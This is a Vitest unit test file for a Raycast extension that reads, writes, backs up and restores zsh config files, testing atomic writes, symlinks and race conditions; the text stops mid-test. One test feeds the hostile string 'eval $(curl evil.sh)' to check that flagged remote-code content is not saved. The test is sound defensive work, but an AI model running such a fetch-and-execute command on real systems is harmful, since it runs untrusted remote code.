/* eslint-disable @typescript-eslint/no-explicit-any */

import {
  readZshrcFile,
  writeZshrcFile,
  getZshrcPath,
  getConfigFileType,
  checkZshrcAccess,
  readZshrcFileRaw,
  getBackupPath,
  restoreFromBackup,
  getBackupInfo,
  readBackupFile,
  deleteBackup,
} from "../lib/zsh";
import { open, readFile, stat, rename, access, unlink, copyFile, chmod } from "fs/promises";
import { getPreferenceValues, confirmAlert, trash } from "@raycast/api";
import { inspectFilePath, inspectBackupPath, validateFileSize, validateZshrcContent } from "../utils/sanitize";
import { FileNotFoundError, FileTooLargeError, SaveCancelledError, WriteError } from "../utils/errors";
import { saveToHistory } from "../lib/history";
import { vi } from "vitest";
import { homedir } from "os";

// Mock dependencies
vi.mock("fs/promises");
vi.mock("@raycast/api");
vi.mock("../utils/sanitize");
vi.mock("../lib/history", () => ({
  saveToHistory: vi.fn().mockResolvedValue(true),
}));

const mockOpen = vi.mocked(open);
const mockReadFile = vi.mocked(readFile);
const mockRename = vi.mocked(rename);
const mockStat = vi.mocked(stat);
const mockAccess = vi.mocked(access);
const mockUnlink = vi.mocked(unlink);
const mockCopyFile = vi.mocked(copyFile);
const mockChmod = vi.mocked(chmod);
const mockTrash = vi.mocked(trash);
const mockSaveToHistory = vi.mocked(saveToHistory);
const mockGetPreferenceValues = vi.mocked(getPreferenceValues);
const mockConfirmAlert = vi.mocked(confirmAlert);
const mockInspectFilePath = vi.mocked(inspectFilePath);
const mockInspectBackupPath = vi.mocked(inspectBackupPath);
const mockValidateFileSize = vi.mocked(validateFileSize);
const mockValidateZshrcContent = vi.mocked(validateZshrcContent);

function enoent(msg = "ENOENT"): Error & { code: string } {
  const err = new Error(msg) as Error & { code: string };
  err.code = "ENOENT";
  return err;
}

function createFakeHandle(overrides?: {
  writeFile?: ReturnType<typeof vi.fn>;
  chmod?: ReturnType<typeof vi.fn>;
  close?: ReturnType<typeof vi.fn>;
}) {
  return {
    writeFile: overrides?.writeFile ?? vi.fn().mockResolvedValue(undefined),
    chmod: overrides?.chmod ?? vi.fn().mockResolvedValue(undefined),
    close: overrides?.close ?? vi.fn().mockResolvedValue(undefined),
  };
}

describe("zsh.ts", () => {
  let activeHandle: ReturnType<typeof createFakeHandle>;

  beforeEach(() => {
    vi.clearAllMocks();
    activeHandle = createFakeHandle();
    mockOpen.mockResolvedValue(activeHandle as any);
    mockGetPreferenceValues.mockReturnValue({
      enableCustomZshrcPath: false,
      customZshrcPath: undefined,
    } as any);
    mockValidateZshrcContent.mockReturnValue({ isValid: true, errors: [] });
    mockValidateFileSize.mockReturnValue(true);
    mockConfirmAlert.mockResolvedValue(true);
    mockUnlink.mockResolvedValue(undefined);
    mockCopyFile.mockResolvedValue(undefined);
    mockChmod.mockResolvedValue(undefined);
    mockTrash.mockResolvedValue(undefined);
    mockReadFile.mockRejectedValue(enoent());
    mockSaveToHistory.mockResolvedValue(true);

    mockInspectFilePath.mockImplementation(async (filePath: string) => ({
      ok: true,
      resolvedPath: filePath,
      canonicalPath: filePath,
      exists: true,
      isSymlink: false,
    }));
    mockInspectBackupPath.mockImplementation(async (backupPath: string) => ({
      ok: true,
      exists: false,
      canonicalPath: backupPath,
    }));
  });

  describe("getZshrcPath", () => {
    it("should return default path when custom path is disabled", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: false,
        customZshrcPath: undefined,
      } as any);

      const path = getZshrcPath();
      expect(path).toBe(`${homedir()}/.zshrc`);
    });

    it("should return custom path when enabled", () => {
      const customPath = "/custom/path/.zshrc";
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: true,
        customZshrcPath: customPath,
      } as any);

      const path = getZshrcPath();
      expect(path).toBe(customPath);
    });

    it("should expand ~ to home directory", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: true,
        customZshrcPath: "~/.config/zshrc",
      } as any);

      const path = getZshrcPath();
      expect(path).toBe(`${homedir()}/.config/zshrc`);
    });

    it("should return default path when checkbox is enabled but path is empty", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: true,
        customZshrcPath: "",
      } as any);

      const path = getZshrcPath();
      expect(path).toBe(`${homedir()}/.zshrc`);
    });

    it("should return default path when checkbox is enabled but path is undefined", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: true,
        customZshrcPath: undefined,
      } as any);

      const path = getZshrcPath();
      expect(path).toBe(`${homedir()}/.zshrc`);
    });
  });

  describe("readZshrcFile", () => {
    it("should successfully read zshrc file", async () => {
      const mockContent = "export PATH=/usr/local/bin:$PATH\nalias ll='ls -la'";
      const mockStats = { size: 1000 };
      const expectedPath = `${homedir()}/.zshrc`;

      mockStat.mockResolvedValue(mockStats as any);
      mockValidateFileSize.mockReturnValue(true);
      mockReadFile.mockResolvedValue(mockContent);

      const result = await readZshrcFile();

      expect(result).toBe(mockContent);
      expect(mockInspectFilePath).toHaveBeenCalledWith(expectedPath, "read");
      expect(mockStat).toHaveBeenCalledWith(expectedPath);
      expect(mockValidateFileSize).toHaveBeenCalledWith(mockStats.size);
      expect(mockReadFile).toHaveBeenCalledWith(expectedPath, { encoding: "utf8" });
    });

    it("should return content larger than 10 KB without truncation", async () => {
      const mockContent = "# comment\n".repeat(3000);
      const mockStats = { size: mockContent.length };

      mockStat.mockResolvedValue(mockStats as any);
      mockValidateFileSize.mockReturnValue(true);
      mockReadFile.mockResolvedValue(mockContent);

      const result = await readZshrcFile();

      expect(result).toBe(mockContent);
      expect(result).not.toContain("(truncated)");
    });

    it("should throw error when file path is invalid", async () => {
      mockInspectFilePath.mockResolvedValue({
        ok: false,
        reason: "unsafe_input",
        message: "Invalid file path",
      });

      await expect(readZshrcFile()).rejects.toThrow("Invalid file path");
    });

    it("should throw FileNotFoundError when inspectFilePath reports not_found", async () => {
      mockInspectFilePath.mockResolvedValue({
        ok: false,
        reason: "not_found",
        code: "ENOENT",
        message: "File not found",
      });

      await expect(readZshrcFile()).rejects.toThrow(FileNotFoundError);
    });

    it("should throw FileTooLargeError when file is too large", async () => {
      mockStat.mockResolvedValue({ size: 1000000 } as any);
      mockValidateFileSize.mockReturnValue(false);

      await expect(readZshrcFile()).rejects.toThrow(FileTooLargeError);
    });

    it("should handle ENOENT error", async () => {
      mockStat.mockRejectedValue(enoent("File not found"));

      await expect(readZshrcFile()).rejects.toThrow(FileNotFoundError);
    });

    it("should handle EACCES error", async () => {
      const mockError = new Error("Permission denied") as Error & { code?: string };
      mockError.code = "EACCES";
      mockStat.mockRejectedValue(mockError);

      await expect(readZshrcFile()).rejects.toThrow();
    });

    it("should handle EPERM error", async () => {
      const mockError = new Error("Permission denied") as Error & { code?: string };
      mockError.code = "EPERM";
      mockStat.mockRejectedValue(mockError);

      await expect(readZshrcFile()).rejects.toThrow();
    });

    it("should handle generic read error", async () => {
      mockStat.mockResolvedValue({ size: 1000 } as any);
      mockReadFile.mockRejectedValue(new Error("Generic read error"));

      await expect(readZshrcFile()).rejects.toThrow();
    });

    it("should handle unknown errors", async () => {
      mockStat.mockRejectedValue("Unknown error");

      await expect(readZshrcFile()).rejects.toThrow();
    });
  });

  describe("writeZshrcFile", () => {
    it("should successfully write to zshrc file via exclusive open + chmod + rename", async () => {
      const content = "export PATH=/usr/local/bin:$PATH\nalias ll='ls -la'";
      const expectedPath = `${homedir()}/.zshrc`;

      mockStat.mockRejectedValue(enoent());
      mockRename.mockResolvedValue(undefined as any);

      await writeZshrcFile(content);

      expect(mockInspectFilePath).toHaveBeenCalledWith(expectedPath, "write");
      expect(mockOpen).toHaveBeenCalledWith(expect.stringContaining(`${expectedPath}.tmp-`), "wx", 0o600);
      expect(activeHandle.writeFile).toHaveBeenCalledWith(content, { encoding: "utf8" });
      expect(activeHandle.chmod).toHaveBeenCalledWith(0o600);
      expect(activeHandle.close).toHaveBeenCalled();
      expect(mockRename).toHaveBeenCalledWith(expect.stringContaining(`${expectedPath}.tmp-`), expectedPath);
    });

    it("should throw error when file path is invalid", async () => {
      mockInspectFilePath.mockResolvedValue({
        ok: false,
        reason: "outside_home",
        message: "Path is outside your home directory",
      });

      await expect(writeZshrcFile("content")).rejects.toThrow("outside your home directory");
    });

    it("should throw error when content is not a string", async () => {
      await expect(writeZshrcFile(123 as any)).rejects.toThrow("Content must be a string");
    });

    it("should handle EACCES error", async () => {
      const mockError = new Error("Permission denied") as Error & { code?: string };
      mockError.code = "EACCES";
      mockStat.mockRejectedValue(enoent());
      mockOpen.mockRejectedValue(mockError);

      await expect(writeZshrcFile("content")).rejects.toThrow();
    });

    it("should handle EPERM error", async () => {
      const mockError = new Error("Permission denied") as Error & { code?: string };
      mockError.code = "EPERM";
      mockStat.mockRejectedValue(enoent());
      mockOpen.mockRejectedValue(mockError);

      await expect(writeZshrcFile("content")).rejects.toThrow();
    });

    it("should handle generic write error", async () => {
      mockStat.mockRejectedValue(enoent());
      mockOpen.mockRejectedValue(new Error("Write failed"));

      await expect(writeZshrcFile("content")).rejects.toThrow();
    });

    it("should handle unknown errors", async () => {
      mockStat.mockRejectedValue(enoent());
      mockOpen.mockRejectedValue("Unknown error");

      await expect(writeZshrcFile("content")).rejects.toThrow();
    });

    it("cleans up owned temp file when handle.writeFile fails with ENOSPC", async () => {
      const enospc = Object.assign(new Error("No space left on device"), { code: "ENOSPC" });
      const failingHandle = createFakeHandle({ writeFile: vi.fn().mockRejectedValue(enospc) });
      mockOpen.mockResolvedValue(failingHandle as any);
      mockStat.mockRejectedValue(enoent());

      await expect(writeZshrcFile("content")).rejects.toThrow("No space left on device");
      expect(failingHandle.close).toHaveBeenCalled();
      expect(mockUnlink).toHaveBeenCalledWith(expect.stringContaining(`${homedir()}/.zshrc.tmp-`));
    });

    it("never unlinks when open fails with EEXIST", async () => {
      const eexist = Object.assign(new Error("File exists"), { code: "EEXIST" });
      mockOpen.mockRejectedValue(eexist);
      mockStat.mockRejectedValue(enoent());

      await expect(writeZshrcFile("content")).rejects.toThrow("File exists");
      expect(mockUnlink).not.toHaveBeenCalled();
    });

    it("cleans up temp file when rename fails", async () => {
      mockStat.mockRejectedValue(enoent());
      mockRename.mockRejectedValue(new Error("EXDEV"));

      await expect(writeZshrcFile("content")).rejects.toThrow();
      expect(mockUnlink).toHaveBeenCalledWith(expect.stringContaining(`${homedir()}/.zshrc.tmp-`));
    });

    it("writes to real target when ~/.zshrc is a symlink", async () => {
      const content = "export TEST=1";
      const expectedPath = `${homedir()}/.zshrc`;
      const realTarget = `${homedir()}/.config/zsh/.zshrc`;

      mockInspectFilePath.mockResolvedValue({
        ok: true,
        resolvedPath: expectedPath,
        canonicalPath: realTarget,
        exists: true,
        isSymlink: true,
      });
      mockStat.mockRejectedValue(enoent());
      mockRename.mockResolvedValue(undefined as any);

      await writeZshrcFile(content);

      expect(mockOpen).toHaveBeenCalledWith(expect.stringContaining(`${realTarget}.tmp-`), "wx", 0o600);
      expect(mockRename).toHaveBeenCalledWith(expect.stringContaining(`${realTarget}.tmp-`), realTarget);
      expect(String(mockOpen.mock.calls[0]?.[0])).not.toContain(`${expectedPath}.tmp-`);
    });

    it("aborts if canonical target changes while awaiting confirmation dialog", async () => {
      const expectedPath = `${homedir()}/.zshrc`;
      mockInspectFilePath
        .mockResolvedValueOnce({
          ok: true,
          resolvedPath: expectedPath,
          canonicalPath: `${homedir()}/dotfiles-a/.zshrc`,
          exists: true,
          isSymlink: true,
        })
        .mockResolvedValueOnce({
          ok: true,
          resolvedPath: expectedPath,
          canonicalPath: `${homedir()}/dotfiles-b/.zshrc`,
          exists: true,
          isSymlink: true,
        });
      mockValidateZshrcContent.mockReturnValue({
        isValid: false,
        errors: ["Line 1 is too long (1200 characters)"],
      });
      mockConfirmAlert.mockResolvedValue(true);

      await expect(writeZshrcFile("x".repeat(1200))).rejects.toThrow(/changed while awaiting confirmation/i);
      expect(mockOpen).not.toHaveBeenCalled();
    });

    it("should warn on validation findings and save when the user confirms", async () => {
      mockValidateZshrcContent.mockReturnValue({
        isValid: false,
        errors: ["Line 3 is too long (1500 characters)"],
      });
      mockConfirmAlert.mockResolvedValue(true);
      mockStat.mockRejectedValue(enoent());
      mockRename.mockResolvedValue(undefined as any);

      const longLine = `export LONG_PATH=${"a".repeat(1500)}`;
      await writeZshrcFile(longLine);

      expect(mockConfirmAlert).toHaveBeenCalledWith(
        expect.objectContaining({
          message: expect.stringContaining("Line 3 is too long"),
        }),
      );
      expect(mockOpen).toHaveBeenCalled();
      expect(mockRename).toHaveBeenCalled();
    });

    it("should not save when the user cancels after validation findings", async () => {
      mockValidateZshrcContent.mockReturnValue({
        isValid: false,
        errors: ["Suspicious pattern: eval with remote code download"],
      });
      mockConfirmAlert.mockResolvedValue(false);

      await expect(writeZshrcFile("eval $(curl evil.sh)")).rejects.toThrow(SaveCancelledError);
      expect(mockOpen).not.toHaveBeenCalled();
    });

    it("does not wrap cancellation in a WriteError", async () => {
      mockValidateZshrcContent.mockReturnValue({
        isValid: false,
        errors: ["Line 1 is too long (1200 characters)"],
      });
      mockConfirmAlert.mockResolvedValue(false);

      const error = await writeZshrcFile("x").catch((e: unknown) => e);
      expect(error).toBeInstanceOf(SaveCancelledError);
      expect(error).not.toBeInstanceOf(WriteError);
    });

    it("should not show an alert when validation passes", async () => {
      mockValidateZshrcContent.mockReturnValue({ isValid: true, errors: [] });
      mockStat.mockRejectedValue(enoent());
      mockRename.mockResolvedValue(undefined as any);

      await writeZshrcFile("alias ll='ls -la'");

      expect(mockConfirmAlert).not.toHaveBeenCalled();
      expect(mockOpen).toHaveBeenCalled();
    });
  });

  describe("getConfigFileType", () => {
    it("should return zshrc by default", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: false,
        configFileType: undefined,
      } as any);

      expect(getConfigFileType()).toBe("zshrc");
    });

    it("should return selected config file type", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: false,
        configFileType: "zprofile",
      } as any);

      expect(getConfigFileType()).toBe("zprofile");
    });

    it("should detect zprofile from custom path", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: true,
        customZshrcPath: "~/.zprofile",
      } as any);

      expect(getConfigFileType()).toBe("zprofile");
    });

    it("should detect zshenv from custom path", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: true,
        customZshrcPath: "/home/user/.zshenv",
      } as any);

      expect(getConfigFileType()).toBe("zshenv");
    });

    it("should default to zshrc for unknown custom paths", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: true,
        customZshrcPath: "/some/custom/config",
      } as any);

      expect(getConfigFileType()).toBe("zshrc");
    });
  });

  describe("checkZshrcAccess", () => {
    it("should return exists=true, readable=true, writable=true when file exists and accessible", async () => {
      const result = await checkZshrcAccess();

      expect(result.path).toBe(`${homedir()}/.zshrc`);
      expect(result.exists).toBe(true);
      expect(result.readable).toBe(true);
      expect(result.writable).toBe(true);
    });

    it("should check parent directory when file does not exist", async () => {
      const expectedPath = `${homedir()}/.zshrc`;
      mockInspectFilePath.mockImplementation(async (_p, mode) => {
        if (mode === "read") {
          return { ok: false, reason: "not_found", code: "ENOENT", message: "File not found" };
        }
        return { ok: true, resolvedPath: expectedPath, canonicalPath: expectedPath, exists: false, isSymlink: false };
      });

      const result = await checkZshrcAccess();

      expect(result.exists).toBe(false);
      expect(result.writable).toBe(true);
      expect(result.readable).toBe(true);
    });

    it("should return writable=false when parent dir is not writable", async () => {
      mockInspectFilePath.mockImplementation(async (_p, mode) => {
        if (mode === "read") {
          return { ok: false, reason: "not_found", code: "ENOENT", message: "File not found" };
        }
        return { ok: false, reason: "permission_denied", code: "EACCES", message: "Parent directory not writable" };
      });

      const result = await checkZshrcAccess();

      expect(result.exists).toBe(false);
      expect(result.writable).toBe(false);
      expect(result.readable).toBe(false);
      expect(result.reason).toContain("Parent directory");
    });

    it("should handle file exists but not readable", async () => {
      mockInspectFilePath.mockImplementation(async (_p, mode) => {
        if (mode === "read") {
          return { ok: false, reason: "permission_denied", code: "EACCES", message: "Permission denied reading" };
        }
        return { ok: false, reason: "permission_denied", code: "EACCES", message: "Permission denied writing" };
      });

      const result = await checkZshrcAccess();

      expect(result.exists).toBe(true);
      expect(result.readable).toBe(false);
      expect(result.writable).toBe(false);
    });

    it("should handle file exists but not writable", async () => {
      const expectedPath = `${homedir()}/.zshrc`;
      mockInspectFilePath.mockImplementation(async (_p, mode) => {
        if (mode === "read") {
          return { ok: true, resolvedPath: expectedPath, canonicalPath: expectedPath, exists: true, isSymlink: false };
        }
        return { ok: false, reason: "permission_denied", code: "EACCES", message: "File is read-only" };
      });

      const result = await checkZshrcAccess();

      expect(result.exists).toBe(true);
      expect(result.readable).toBe(true);
      expect(result.writable).toBe(false);
      expect(result.reason).toContain("read-only");
    });
  });

  describe("readZshrcFileRaw", () => {
    it("should read file without truncation", async () => {
      const mockContent = "export PATH=/usr/local/bin:$PATH\nalias ll='ls -la'";
      mockStat.mockResolvedValue({ size: 1000 } as any);
      mockReadFile.mockResolvedValue(mockContent);

      const result = await readZshrcFileRaw();

      expect(result).toBe(mockContent);
    });

    it("should throw error for invalid path", async () => {
      mockInspectFilePath.mockResolvedValue({
        ok: false,
        reason: "unsafe_input",
        message: "Invalid file path",
      });

      await expect(readZshrcFileRaw()).rejects.toThrow("Invalid file path");
    });

    it("should throw FileNotFoundError when file is missing", async () => {
      mockInspectFilePath.mockResolvedValue({
        ok: false,
        reason: "not_found",
        code: "ENOENT",
        message: "File not found",
      });

      await expect(readZshrcFileRaw()).rejects.toThrow(FileNotFoundError);
    });

    it("should throw FileTooLargeError for large files", async () => {
      mockStat.mockResolvedValue({ size: 10000000 } as any);
      mockValidateFileSize.mockReturnValue(false);

      await expect(readZshrcFileRaw()).rejects.toThrow(FileTooLargeError);
    });

    it("should handle EACCES error", async () => {
      const mockError = new Error("Permission denied") as Error & { code?: string };
      mockError.code = "EACCES";
      mockStat.mockResolvedValue({ size: 1000 } as any);
      mockReadFile.mockRejectedValue(mockError);

      await expect(readZshrcFileRaw()).rejects.toThrow();
    });

    it("should handle unknown errors", async () => {
      mockStat.mockRejectedValue("Unknown error");

      await expect(readZshrcFileRaw()).rejects.toThrow();
    });
  });

  describe("getBackupPath", () => {
    it("should return path with .bak extension", () => {
      mockGetPreferenceValues.mockReturnValue({ enableCustomZshrcPath: false } as any);
      expect(getBackupPath()).toBe(`${homedir()}/.zshrc.bak`);
    });

    it("should use custom path when set", () => {
      mockGetPreferenceValues.mockReturnValue({
        enableCustomZshrcPath: true,
        customZshrcPath: "/custom/path/.zshrc",
      } as any);
      expect(getBackupPath()).toBe("/custom/path/.zshrc.bak");
    });
  });

  describe("restoreFromBackup", () => {
    it("stages both temp files BEFORE renaming live, then commits .bak and saves History", async () => {
      const zshrcPath = `${homedir()}/.zshrc`;
      const backupPath = `${zshrcPath}.bak`;

      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: backupPath,
        stat: { size: 9, ino: 101, dev: 1, mtimeMs: 1000, mtime: new Date(1000) } as any,
      });
      mockAccess.mockResolvedValue(undefined);
      mockStat.mockResolvedValue({ size: 10, mode: 0o100644 } as any);
      mockReadFile
        .mockResolvedValueOnce(Buffer.from("v1-backup") as any) // read backup
        .mockResolvedValueOnce(Buffer.from("v2-current") as any); // read bounded live for History
      mockRename.mockResolvedValue(undefined as any);

      const result = await restoreFromBackup({ expectedBackupPath: backupPath });

      expect(result).toEqual({
        backupPath,
        hadPreviousConfig: true,
        backupRotated: true,
        historySaved: true,
        liveTooLargeForHistory: false,
      });
      // Both temp files staged BEFORE any rename
      expect(mockOpen).toHaveBeenCalledWith(expect.stringContaining(`${zshrcPath}.tmp-`), "wx", 0o644);
      expect(mockCopyFile).toHaveBeenCalledWith(
        zshrcPath,
        expect.stringContaining(`${backupPath}.tmp-`),
        expect.any(Number),
      );
      expect(mockChmod).toHaveBeenCalledWith(expect.stringContaining(`${backupPath}.tmp-`), 0o600);
      // First rename commits live target, second rename commits pre-staged .bak
      expect(mockRename.mock.calls[0]?.[1]).toBe(zshrcPath);
      expect(mockRename.mock.calls[1]?.[1]).toBe(backupPath);
      expect(mockSaveToHistory).toHaveBeenCalledWith("Restore from backup", "v2-current");
    });

    it("aborts cleanly leaving both live and .bak untouched when staging the live copy fails with ENOSPC", async () => {
      const zshrcPath = `${homedir()}/.zshrc`;
      const backupPath = `${zshrcPath}.bak`;

      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: backupPath,
        stat: { size: 9, ino: 101, dev: 1, mtimeMs: 1000, mtime: new Date(1000) } as any,
      });
      mockAccess.mockResolvedValue(undefined);
      mockStat.mockResolvedValue({ size: 10, mode: 0o100644 } as any);
      mockReadFile
        .mockResolvedValueOnce(Buffer.from("v1-backup") as any)
        .mockResolvedValueOnce(Buffer.from("v2-current") as any);
      mockCopyFile.mockRejectedValueOnce(Object.assign(new Error("ENOSPC"), { code: "ENOSPC" }));

      await expect(restoreFromBackup()).rejects.toThrow("ENOSPC");

      // Neither live nor .bak was ever renamed!
      expect(mockRename).not.toHaveBeenCalled();
      expect(mockUnlink).toHaveBeenCalledWith(expect.stringContaining(`${zshrcPath}.tmp-`));
      expect(mockSaveToHistory).not.toHaveBeenCalled();
    });

    it("aborts without overwriting a newer .bak if backup metadata changed during confirmation", async () => {
      const zshrcPath = `${homedir()}/.zshrc`;
      const backupPath = `${zshrcPath}.bak`;

      mockInspectBackupPath
        .mockResolvedValueOnce({
          ok: true,
          exists: true,
          canonicalPath: backupPath,
          stat: { size: 9, ino: 101, dev: 1, mtimeMs: 1000, mtime: new Date(1000) } as any,
        })
        .mockResolvedValueOnce({
          ok: true,
          exists: true,
          canonicalPath: backupPath,
          stat: { size: 12, ino: 202, dev: 1, mtimeMs: 2000, mtime: new Date(2000) } as any,
        });
      mockAccess.mockResolvedValue(undefined);
      mockStat.mockResolvedValue({ size: 10, mode: 0o100644 } as any);
      mockReadFile
        .mockResolvedValueOnce(Buffer.from("v1-backup") as any)
        .mockResolvedValueOnce(Buffer.from("v2-current") as any);

      await expect(restoreFromBackup()).rejects.toThrow(/backup file changed/i);
      expect(mockRename).not.toHaveBeenCalled();
      expect(mockSaveToHistory).not.toHaveBeenCalled();
    });

    it("aborts if expectedBackupPath does not match resolved canonical backup path", async () => {
      const backupPath = `${homedir()}/.zshrc.bak`;
      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: backupPath,
        stat: { size: 9, mtime: new Date() } as any,
      });

      await expect(restoreFromBackup({ expectedBackupPath: `${homedir()}/other/.zshrc.bak` })).rejects.toThrow(
        /backup target changed/i,
      );
      expect(mockOpen).not.toHaveBeenCalled();
      expect(mockRename).not.toHaveBeenCalled();
    });

    it("aborts without overwriting live config if it changed during staging", async () => {
      const zshrcPath = `${homedir()}/.zshrc`;
      const backupPath = `${zshrcPath}.bak`;

      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: backupPath,
        stat: { size: 9, ino: 101, dev: 1, mtimeMs: 1000, mtime: new Date(1000) } as any,
      });
      mockAccess.mockResolvedValue(undefined);
      mockStat
        .mockResolvedValueOnce({ size: 10, ino: 10, dev: 1, mtimeMs: 1000, mode: 0o100644 } as any)
        .mockResolvedValueOnce({ size: 15, ino: 11, dev: 1, mtimeMs: 2000, mode: 0o100644 } as any);
      mockReadFile
        .mockResolvedValueOnce(Buffer.from("v1-backup") as any)
        .mockResolvedValueOnce(Buffer.from("v2-current") as any);

      await expect(restoreFromBackup()).rejects.toThrow(/config file changed/i);
      expect(mockRename).not.toHaveBeenCalled();
      expect(mockUnlink).toHaveBeenCalledWith(expect.stringContaining(`${zshrcPath}.tmp-`));
      expect(mockUnlink).toHaveBeenCalledWith(expect.stringContaining(`${backupPath}.tmp-`));
    });

    it("aborts without overwriting a newly created live config if ~/.zshrc appeared during staging", async () => {
      const zshrcPath = `${homedir()}/.zshrc`;
      const backupPath = `${zshrcPath}.bak`;

      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: backupPath,
        stat: { size: 9, ino: 101, dev: 1, mtimeMs: 1000, mtime: new Date(1000) } as any,
      });
      mockAccess.mockResolvedValue(undefined);
      mockStat
        .mockRejectedValueOnce(enoent())
        .mockResolvedValueOnce({ size: 12, ino: 55, dev: 1, mtimeMs: 3000, mode: 0o100644 } as any);
      mockReadFile.mockResolvedValueOnce(Buffer.from("v1-backup") as any);

      await expect(restoreFromBackup()).rejects.toThrow(/config file was created/i);
      expect(mockRename).not.toHaveBeenCalled();
    });

    it("preserves staged recovery copy instead of overwriting a newer .bak created between renames", async () => {
      const zshrcPath = `${homedir()}/.zshrc`;
      const backupPath = `${zshrcPath}.bak`;

      mockInspectBackupPath
        .mockResolvedValueOnce({
          ok: true,
          exists: true,
          canonicalPath: backupPath,
          stat: { size: 9, ino: 101, dev: 1, mtimeMs: 1000, mtime: new Date(1000) } as any,
        })
        .mockResolvedValueOnce({
          ok: true,
          exists: true,
          canonicalPath: backupPath,
          stat: { size: 9, ino: 101, dev: 1, mtimeMs: 1000, mtime: new Date(1000) } as any,
        })
        .mockResolvedValueOnce({
          ok: true,
          exists: true,
          canonicalPath: backupPath,
          stat: { size: 18, ino: 303, dev: 1, mtimeMs: 5000, mtime: new Date(5000) } as any,
        });
      mockAccess.mockResolvedValue(undefined);
      mockStat.mockResolvedValue({ size: 10, ino: 10, dev: 1, mtimeMs: 1000, mode: 0o100644 } as any);
      mockReadFile
        .mockResolvedValueOnce(Buffer.from("v1-backup") as any)
        .mockResolvedValueOnce(Buffer.from("v2-current") as any);
      mockRename.mockResolvedValue(undefined as any);

      const result = await restoreFromBackup();

      expect(mockRename).toHaveBeenCalledTimes(1);
      expect(mockRename).toHaveBeenCalledWith(expect.stringContaining(`${zshrcPath}.tmp-`), zshrcPath);
      expect(result.backupRotated).toBe(false);
      expect(result.preservedRecoveryPath).toContain(`${backupPath}.tmp-`);
    });

    it("leaves .bak untouched when the live rename fails during restore", async () => {
      const zshrcPath = `${homedir()}/.zshrc`;
      const backupPath = `${zshrcPath}.bak`;

      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: backupPath,
        stat: { size: 9, ino: 101, dev: 1, mtimeMs: 1000, mtime: new Date(1000) } as any,
      });
      mockAccess.mockResolvedValue(undefined);
      mockStat.mockResolvedValue({ size: 10, mode: 0o100644 } as any);
      mockReadFile
        .mockResolvedValueOnce(Buffer.from("v1-backup") as any)
        .mockResolvedValueOnce(Buffer.from("v2-current") as any);
      mockRename.mockRejectedValueOnce(Object.assign(new Error("ENOSPC"), { code: "ENOSPC" }));

      await expect(restoreFromBackup()).rejects.toThrow("ENOSPC");

      expect(mockRename).toHaveBeenCalledTimes(1);
      expect(mockRename.mock.calls[0]?.[1]).toBe(zshrcPath);
      expect(mockUnlink).toHaveBeenCalledWith(expect.stringContaining(`${zshrcPath}.tmp-`));
      expect(mockUnlink).toHaveBeenCalledWith(expect.stringContaining(`${backupPath}.tmp-`));
      expect(mockSaveToHistory).not.toHaveBeenCalled();
    });

    it("should throw error when backup file does not exist", async () => {
      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: false,
        canonicalPath: `${homedir()}/.zshrc.bak`,
      });

      await expect(restoreFromBackup()).rejects.toThrow("No backup file found");
    });

    it("should propagate permission errors when reading backup", async () => {
      const mockError = new Error("Permission denied") as Error & { code?: string };
      mockError.code = "EACCES";
      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: `${homedir()}/.zshrc.bak`,
        stat: { size: 10, mtime: new Date() } as any,
      });
      mockAccess.mockResolvedValue(undefined);
      mockReadFile.mockRejectedValue(mockError);

      await expect(restoreFromBackup()).rejects.toThrow("Permission denied");
    });
  });

  describe("getBackupInfo", () => {
    it("should return backup info when backup exists", async () => {
      const mtime = new Date("2024-01-15T10:00:00Z");
      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: `${homedir()}/.zshrc.bak`,
        stat: { size: 1024, mtime } as any,
      });

      const result = await getBackupInfo();

      expect(result.exists).toBe(true);
      expect(result.path).toBe(`${homedir()}/.zshrc.bak`);
      expect(result.size).toBe(1024);
      expect(result.modifiedAt).toEqual(mtime);
      expect(result.sizeFormatted).toBe("1.0 KB");
      expect(result.error).toBeUndefined();
    });

    it("should return exists=false when backup does not exist", async () => {
      const result = await getBackupInfo();

      expect(result.exists).toBe(false);
      expect(result.path).toBe(`${homedir()}/.zshrc.bak`);
      expect(result.size).toBe(0);
      expect(result.modifiedAt).toBeNull();
      expect(result.sizeFormatted).toBe("0 B");
      expect(result.error).toBeUndefined();
    });

    it("should surface error message when config path is broken symlink", async () => {
      mockInspectFilePath.mockResolvedValue({
        ok: false,
        reason: "broken_symlink",
        message: "Broken symlink: points to missing target",
      });

      const result = await getBackupInfo();

      expect(result.exists).toBe(false);
      expect(result.error).toContain("Broken symlink");
    });

    it("should format bytes, kilobytes, and megabytes correctly", async () => {
      mockInspectBackupPath.mockResolvedValueOnce({
        ok: true,
        exists: true,
        canonicalPath: `${homedir()}/.zshrc.bak`,
        stat: { size: 500, mtime: new Date() } as any,
      });
      expect((await getBackupInfo()).sizeFormatted).toBe("500 B");

      mockInspectBackupPath.mockResolvedValueOnce({
        ok: true,
        exists: true,
        canonicalPath: `${homedir()}/.zshrc.bak`,
        stat: { size: 2048, mtime: new Date() } as any,
      });
      expect((await getBackupInfo()).sizeFormatted).toBe("2.0 KB");

      mockInspectBackupPath.mockResolvedValueOnce({
        ok: true,
        exists: true,
